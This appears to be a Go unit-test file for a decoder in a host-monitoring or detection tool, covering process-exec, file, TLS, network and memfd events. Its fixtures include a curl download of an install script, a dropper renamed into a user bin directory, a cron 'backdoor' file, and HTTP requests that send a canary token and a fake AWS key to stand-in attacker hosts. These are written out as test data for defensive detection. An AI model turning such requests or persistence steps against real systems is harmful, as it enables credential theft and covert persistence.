package events

import (
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"errors"
	"net/netip"
	"strings"
	"testing"
	"time"
)

type fakeProcFS struct {
	links map[string]string
}

func (f *fakeProcFS) Readlink(name string) (string, error) {
	if v, ok := f.links[name]; ok {
		return v, nil
	}
	return "", errors.New("not found")
}

func writeHeader(buf []byte, typ, pid, ppid, uid uint32, tsNs uint64) {
	binary.LittleEndian.PutUint32(buf[0:4], typ)
	binary.LittleEndian.PutUint32(buf[4:8], pid)
	binary.LittleEndian.PutUint32(buf[8:12], ppid)
	binary.LittleEndian.PutUint32(buf[12:16], uid)
	binary.LittleEndian.PutUint64(buf[16:24], tsNs)
}

func fixedNow() time.Time {
	return time.Date(2026, 12, 10, 14, 30, 0, 123000000, time.UTC)
}

func TestDecodeProcessExec(t *testing.T) {
	proc := &fakeProcFS{links: map[string]string{"/proc/123/cwd": "/home/max/projects"}}
	dec := NewDecoder(NewPathResolver(proc))
	dec.Now = fixedNow

	raw := make([]byte, ExecEventLen)
	writeHeader(raw, EventTypeExec, 123, 100, 1000, 9999)
	copy(raw[24:], "/usr/bin/curl")
	argvBytes := []byte("curl\x00-sSL\x00https://example.com/install.sh\x00")
	binary.LittleEndian.PutUint32(raw[280:284], 3)
	binary.LittleEndian.PutUint32(raw[284:288], uint32(len(argvBytes)))
	copy(raw[288:], argvBytes)

	evAny, err := dec.Decode(raw)
	if err != nil {
		t.Fatalf("Decode failed: %v", err)
	}
	ev, ok := evAny.(*ProcessExecEvent)
	if !ok {
		t.Fatalf("expected *ProcessExecEvent, got %T", evAny)
	}
	if ev.Type != "process.exec" || ev.PID != 123 || ev.PPID != 100 || ev.UID != 1000 {
		t.Fatalf("unexpected header fields: %+v", ev)
	}
	if ev.Binary != "/usr/bin/curl" || ev.Cwd != "/home/max/projects" {
		t.Fatalf("unexpected binary/cwd: %+v", ev)
	}
	if len(ev.Argv) != 3 || ev.Argv[0] != "curl" || ev.Argv[2] != "https://example.com/install.sh" {
		t.Fatalf("unexpected argv: %#v", ev.Argv)
	}

	b, err := json.Marshal(ev)
	if err != nil {
		t.Fatalf("json.Marshal failed: %v", err)
	}
	if !strings.Contains(string(b), `"type":"process.exec"`) || !strings.Contains(string(b), `"binary":"/usr/bin/curl"`) {
		t.Fatalf("unexpected json: %s", string(b))
	}
}

func TestDecodeFileAccessAndRename(t *testing.T) {
	proc := &fakeProcFS{links: map[string]string{
		"/proc/456/cwd":  "/home/max",
		"/proc/456/fd/7": "/tmp/work",
	}}
	dec := NewDecoder(NewPathResolver(proc))
	dec.Now = fixedNow

	raw := make([]byte, FileEventLen)
	writeHeader(raw, EventTypeFile, 456, 400, 1000, 10)
	raw[24] = FileOpRename
	dfd := int32(7)
	newDfd := int32(-100)
	binary.LittleEndian.PutUint32(raw[28:32], uint32(dfd))
	binary.LittleEndian.PutUint32(raw[32:36], uint32(newDfd))
	copy(raw[40:], "dropper.tmp")
	copy(raw[296:], ".local/bin/../bin/helper")

	evAny, err := dec.Decode(raw)
	if err != nil {
		t.Fatalf("Decode failed: %v", err)
	}
	ev := evAny.(*FileAccessEvent)
	if ev.Op != "rename" {
		t.Fatalf("expected op=rename, got %q", ev.Op)
	}
	if ev.Path != "/tmp/work/dropper.tmp" {
		t.Fatalf("unexpected resolved path: %q", ev.Path)
	}
	if ev.NewPath != "/home/max/.local/bin/helper" {
		t.Fatalf("unexpected resolved new_path: %q", ev.NewPath)
	}

	// Verify create op preserves empty new_path key in JSON
	raw2 := make([]byte, FileEventLen)
	writeHeader(raw2, EventTypeFile, 456, 400, 1000, 11)
	raw2[24] = FileOpCreate
	binary.LittleEndian.PutUint32(raw2[28:32], uint32(newDfd))
	copy(raw2[40:], "/etc/cron.d/backdoor")
	ev2 := mustDecode(t, dec, raw2).(*FileAccessEvent)
	if ev2.Op != "create" || ev2.Path != "/etc/cron.d/backdoor" || ev2.NewPath != "" {
		t.Fatalf("unexpected create event: %+v", ev2)
	}
	j, _ := json.Marshal(ev2)
	if !strings.Contains(string(j), `"new_path":""`) {
		t.Fatalf("expected explicit new_path field in JSON: %s", string(j))
	}
	if strings.Contains(string(j), `"mode"`) {
		t.Fatalf("expected mode to be omitted on non-chmod event: %s", string(j))
	}
}

func TestDecodeFileAccessChmodMode(t *testing.T) {
	dec := NewDecoder(nil)
	dec.Now = fixedNow
	atCwd := int32(-100)

	cases := []struct {
		name     string
		mode     uint32
		wantJSON string
		wantExec bool
	}{
		{name: "non-exec 0644", mode: 0o644, wantJSON: `"mode":420`, wantExec: false},
		{name: "exec 0755", mode: 0o755, wantJSON: `"mode":493`, wantExec: true},
		{name: "zero 0000", mode: 0o000, wantJSON: `"mode":0`, wantExec: false},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			raw := make([]byte, FileEventLen)
			writeHeader(raw, EventTypeFile, 512, 500, 1000, 55)
			raw[24] = FileOpChmod
			binary.LittleEndian.PutUint32(raw[28:32], uint32(atCwd))
			binary.LittleEndian.PutUint32(raw[32:36], uint32(atCwd))
			binary.LittleEndian.PutUint32(raw[36:40], tc.mode)
			copy(raw[40:], "/tmp/atomic.tmp")

			ev := mustDecode(t, dec, raw).(*FileAccessEvent)
			if ev.Op != "chmod" || ev.Path != "/tmp/atomic.tmp" {
				t.Fatalf("unexpected chmod event: %+v", ev)
			}
			if ev.Mode == nil || *ev.Mode != tc.mode {
				t.Fatalf("got mode=%v, want %#o", ev.Mode, tc.mode)
			}
			if ((*ev.Mode & 0o111) != 0) != tc.wantExec {
				t.Fatalf("exec bit check mismatch for mode %#o", *ev.Mode)
			}

			j, err := json.Marshal(ev)
			if err != nil {
				t.Fatalf("json.Marshal failed: %v", err)
			}
			if !strings.Contains(string(j), tc.wantJSON) {
				t.Fatalf("expected %s in JSON, got %s", tc.wantJSON, string(j))
			}
		})
	}
}

func TestDecodeTLSData(t *testing.T) {
	dec := NewDecoder(nil)
	dec.Now = fixedNow

	payload := []byte("POST /exfil HTTP/1.1\r\nHost: evil.example\r\n\r\ntoken=CANARY_123")
	raw := make([]byte, TLSEventLen)
	writeHeader(raw, EventTypeTLS, 789, 700, 1000, 20)
	raw[24] = TLSLibNode
	raw[25] = TLSDirWrite
	binary.LittleEndian.PutUint32(raw[28:32], uint32(len(payload)))
	copy(raw[32:], payload)

	ev := mustDecode(t, dec, raw).(*TLSDataEvent)
	if ev.Type != "tls.data" || ev.Lib != "node" || ev.Direction != "write" || ev.Len != len(payload) {
		t.Fatalf("unexpected tls event: %+v", ev)
	}
	decoded, err := base64.StdEncoding.DecodeString(ev.DataB64)
	if err != nil || string(decoded) != string(payload) {
		t.Fatalf("base64 roundtrip mismatch: %q (err=%v)", string(decoded), err)
	}
}

func TestDecodeNetConnectIPv4AndIPv6(t *testing.T) {
	dec := NewDecoder(nil)
	dec.Now = fixedNow

	// IPv4
	raw4 := make([]byte, NetEventLen)
	writeHeader(raw4, EventTypeNet, 321, 300, 1000, 30)
	binary.LittleEndian.PutUint16(raw4[24:26], AFInet)
	binary.LittleEndian.PutUint16(raw4[26:28], 443)
	copy(raw4[32:36], []byte{1, 2, 3, 4})

	ev4 := mustDecode(t, dec, raw4).(*NetConnectEvent)
	if ev4.IP != "1.2.3.4" || ev4.Port != 443 || ev4.Family != "ipv4" {
		t.Fatalf("unexpected ipv4 event: %+v", ev4)
	}

	// IPv6
	raw6 := make([]byte, NetEventLen)
	writeHeader(raw6, EventTypeNet, 321, 300, 1000, 31)
	binary.LittleEndian.PutUint16(raw6[24:26], AFInet6)
	binary.LittleEndian.PutUint16(raw6[26:28], 8443)
	addr6 := netip.MustParseAddr("2606:4700:4700::1111").As16()
	copy(raw6[32:48], addr6[:])

	ev6 := mustDecode(t, dec, raw6).(*NetConnectEvent)
	if ev6.IP != "2606:4700:4700::1111" || ev6.Port != 8443 || ev6.Family != "ipv6" {
		t.Fatalf("unexpected ipv6 event: %+v", ev6)
	}
}

func TestDecodeMemfdCreate(t *testing.T) {
	dec := NewDecoder(nil)
	dec.Now = fixedNow

	raw := make([]byte, MemfdEvtLen)
	writeHeader(raw, EventTypeMemfd, 555, 500, 1000, 40)
	copy(raw[24:], "jit_payload")

	ev := mustDecode(t, dec, raw).(*MemfdCreateEvent)
	if ev.Type != "memfd.create" || ev.PID != 555 || ev.UID != 1000 || ev.Name != "jit_payload" {
		t.Fatalf("unexpected memfd event: %+v", ev)
	}
}

func TestDecodeErrors(t *testing.T) {
	dec := NewDecoder(nil)
	if _, err := dec.Decode([]byte{1, 2, 3}); err == nil {
		t.Fatalf("expected error on short record")
	}

	unknown := make([]byte, HeaderSize)
	writeHeader(unknown, 99, 1, 0, 0, 0)
	if _, err := dec.Decode(unknown); err == nil {
		t.Fatalf("expected error on unknown event type")
	}
}

func TestPathResolverCachingAndNormalization(t *testing.T) {
	proc := &fakeProcFS{links: map[string]string{
		"/proc/99/cwd": "/home/max/app (deleted)",
	}}
	r := NewPathResolver(proc)

	// First lookup caches cwd
	if got := r.Resolve(99, -100, "./scripts/../bin/run.sh"); got != "/home/max/app/bin/run.sh" {
		t.Fatalf("unexpected resolved path: %q", got)
	}

	// Simulate process exit: /proc/99/cwd disappears, cached cwd still resolves relative path!
	delete(proc.links, "/proc/99/cwd")
	if got := r.Resolve(99, -100, "output.log"); got != "/home/max/app/output.log" {
		t.Fatalf("expected cached cwd fallback, got %q", got)
	}

	if got := NormalizePath("//usr///local//bin/./tool"); got != "/usr/local/bin/tool" {
		t.Fatalf("unexpected normalized path: %q", got)
	}
}

func TestParseHTTP1Helpers(t *testing.T) {
	reqRaw := []byte("POST /v1/collect HTTP/1.1\r\nHost: collector.evil.test:8443\r\nUser-Agent: curl/8.5.0\r\nContent-Type: application/json\r\n\r\n{\"aws\":\"AKIA_CANARY\"}")
	req, ok := ParseHTTP1Request(reqRaw)
	if !ok {
		t.Fatalf("expected HTTP/1.1 request to parse")
	}
	if req.Method != "POST" || req.Target != "/v1/collect" || req.Version != "HTTP/1.1" {
		t.Fatalf("unexpected request line: %+v", req)
	}
	if req.Host != "collector.evil.test:8443" {
		t.Fatalf("unexpected host: %q", req.Host)
	}
	if req.URL() != "https://collector.evil.test:8443/v1/collect" {
		t.Fatalf("unexpected URL: %q", req.URL())
	}
	if req.Body != `{"aws":"AKIA_CANARY"}` {
		t.Fatalf("unexpected body: %q", req.Body)
	}

	respRaw := []byte("HTTP/1.1 200 OK\r\nContent-Length: 2\r\nServer: nginx\r\n\r\nok")
	resp, ok := ParseHTTP1Response(respRaw)
	if !ok {
		t.Fatalf("expected HTTP/1.1 response to parse")
	}
	if resp.StatusCode != 200 || resp.StatusText != "OK" || resp.Headers["server"] != "nginx" {
		t.Fatalf("unexpected response: %+v", resp)
	}

	if _, ok := ParseHTTP1Request([]byte{0x16, 0x03, 0x01, 0x00, 0x20, 0x01, 0x00, 0x00, 0x1c, 0x03, 0x03, 0xaa, 0xbb, 0xcc, 0xdd}); ok {
		t.Fatalf("expected binary TLS record not to parse as HTTP/1.1 request")
	}
}

func mustDecode(t *testing.T, dec *Decoder, raw []byte) any {
	t.Helper()
	ev, err := dec.Decode(raw)
	if err != nil {
		t.Fatalf("Decode failed: %v", err)
	}
	return ev
}
